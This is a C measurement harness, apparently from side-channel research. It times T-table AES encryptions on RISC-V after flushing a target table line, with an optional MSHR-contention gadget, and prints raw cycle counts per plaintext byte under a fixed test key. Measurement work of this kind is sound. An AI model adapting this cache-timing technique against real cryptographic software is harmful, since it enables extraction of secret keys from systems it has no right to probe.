/* Raw-sample harness for both baseline (K=0) and the MSHR contention gadget
 * (K>0). Prints every per-trial cycle count so the host can inject a noise
 * model and compare data efficiency.  argv: [target_line] [trials] [K]
 */
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include "aes_core.h"
static inline uint64_t rdcycle(void){ uint64_t c; asm volatile("rdcycle %0":"=r"(c)); return c; }
static inline void flush(volatile void*p){
    asm volatile("cbo.flush (%0)"::"r"(p):"memory");
    asm volatile("fence rw,rw":::"memory");
}
static uint64_t rng; static inline uint64_t xs(void){ rng^=rng<<13; rng^=rng>>7; rng^=rng<<17; return rng; }
static const uint8_t KEY[16]={0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,15};
#define GBUF_BYTES (4u*1024*1024)
#define GSTRIDE (64*5)
#define KMAX 600
static uint8_t gbuf[GBUF_BYTES] __attribute__((aligned(64)));
static volatile uint64_t gsink;
int main(int argc,char**argv){
    int tl=(argc>1)?atoi(argv[1]):0, trials=(argc>2)?atoi(argv[2]):64, K=(argc>3)?atoi(argv[3]):0;
    if(K>KMAX)K=KMAX; rng=0x12345678abcdefULL;
    aes_gen_tables(); uint32_t rk[44]; aes_key_expand(KEY,rk);
    uint8_t*te0=(uint8_t*)aes_te0_base(); volatile void*tgt=te0+tl*64;
    for(unsigned i=0;i<GBUF_BYTES;i++) gbuf[i]=(uint8_t)i;
    printf("ESTRAW target_line=%d trials=%d K=%d k0=0x%02x\n",tl,trials,K,KEY[0]);
    uint64_t tmp[KMAX]; uint8_t pt[16],ct[16];
    for(int p0=0;p0<256;p0++){
        printf("%d",p0);
        for(int t=0;t<trials;t++){
            for(int i=1;i<16;i++) pt[i]=(uint8_t)xs(); pt[0]=(uint8_t)p0;
            flush(tgt);
            for(int i=0;i<K;i++) flush(&gbuf[(size_t)i*GSTRIDE]);
            asm volatile("fence rw,rw":::"memory");
            uint64_t c0=rdcycle();
            for(int i=0;i<K;i++) tmp[i]=gbuf[(size_t)i*GSTRIDE];
            aes_encrypt(pt,ct,rk);
            uint64_t c1=rdcycle();
            uint64_t s=0; for(int i=0;i<K;i++) s^=tmp[i]; gsink^=s^ct[0];
            printf(" %llu",(unsigned long long)(c1-c0));
        }
        printf("\n");
    }
    printf("DONE gsink=%llu\n",(unsigned long long)gsink); return 0;
}
